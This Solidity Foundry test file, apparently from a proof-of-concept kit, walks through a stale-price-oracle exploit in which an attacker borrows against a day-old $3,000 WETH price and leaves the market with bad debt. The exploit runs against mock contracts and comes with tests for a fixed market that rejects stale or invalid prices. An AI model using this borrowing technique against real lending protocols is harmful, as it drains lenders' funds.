// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {PoCBase} from "poc-kit/PoCBase.sol";
import {MockERC20} from "poc-kit/utils/MockERC20.sol";
import {MockAggregator} from "poc-kit/utils/MockAggregator.sol";
import {LendingMarket} from "poc-kit/examples/stale-oracle/LendingMarket.sol";
import {LendingMarketFixed} from "poc-kit/examples/stale-oracle/LendingMarketFixed.sol";

contract StaleOracleTest is PoCBase {
    MockERC20 internal weth;
    MockERC20 internal usd;
    MockAggregator internal feed;

    uint256 internal constant LIQUIDITY = 1_000_000e18;
    uint256 internal constant COLLATERAL = 100e18; // 100 WETH
    int256 internal constant PRICE_BEFORE = 3_000e8; // last reported price
    uint256 internal constant PRICE_REAL = 1_500e8; // market price after the crash
    uint256 internal constant MAX_AGE = 1 hours;

    function setUp() public {
        vm.warp(1_700_000_000);
        weth = new MockERC20("Wrapped Ether", "WETH", 18);
        usd = new MockERC20("USD Stable", "USD", 18);
        feed = new MockAggregator(8);
        feed.setAnswer(PRICE_BEFORE, block.timestamp);
        weth.mint(attacker, COLLATERAL);
    }

    function _deployAndBorrowAfterStall(LendingMarket market) internal returns (uint256 borrowed) {
        usd.mint(address(market), LIQUIDITY);

        // The feed stops updating for a day while the real price halves.
        vm.warp(block.timestamp + 1 days);

        vm.startPrank(attacker);
        weth.approve(address(market), COLLATERAL);
        market.depositCollateral(COLLATERAL);
        borrowed = market.maxBorrow(attacker);
        market.borrow(borrowed);
        vm.stopPrank();
    }

    /// @notice The attacker borrows against the stale $3,000 price. At the real
    ///         $1,500 price the loan is undercollateralised, and the market eats
    ///         the difference as bad debt.
    function test_exploit_borrowAgainstStalePrice() public {
        LendingMarket market = new LendingMarket(weth, usd, feed);
        snapshot(address(usd), attacker);

        uint256 borrowed = _deployAndBorrowAfterStall(market);

        uint256 collateralValueReal = COLLATERAL * PRICE_REAL / 1e8;
        uint256 badDebt = borrowed - collateralValueReal;

        logDelta("attacker", address(usd), attacker);
        assertEq(borrowed, 225_000e18, "borrowed at 75% of the stale price");
        assertGt(borrowed, collateralValueReal, "loan exceeds real collateral value");
        assertEq(badDebt, 75_000e18, "bad debt for the market");
    }

    /// @notice The fixed market refuses to price collateral with a stale feed.
    function test_fix_rejectsStalePrice() public {
        LendingMarketFixed market = new LendingMarketFixed(weth, usd, feed, MAX_AGE);
        usd.mint(address(market), LIQUIDITY);
        uint256 reportedAt = block.timestamp;
        vm.warp(block.timestamp + 1 days);

        vm.startPrank(attacker);
        weth.approve(address(market), COLLATERAL);
        market.depositCollateral(COLLATERAL);
        vm.expectRevert(abi.encodeWithSelector(LendingMarketFixed.StalePrice.selector, reportedAt));
        market.borrow(1e18);
        vm.stopPrank();
    }

    /// @notice The fixed market rejects non-positive answers.
    function test_fix_rejectsNonPositivePrice() public {
        LendingMarketFixed market = new LendingMarketFixed(weth, usd, feed, MAX_AGE);
        feed.setAnswer(0, block.timestamp);
        vm.expectRevert(abi.encodeWithSelector(LendingMarketFixed.InvalidPrice.selector, int256(0)));
        market.price();
    }

    /// @notice A fresh price still works, so the fix does not break normal use.
    function test_fix_freshPriceStillWorks() public {
        LendingMarketFixed market = new LendingMarketFixed(weth, usd, feed, MAX_AGE);
        assertEq(market.price(), 3_000e8);
    }
}
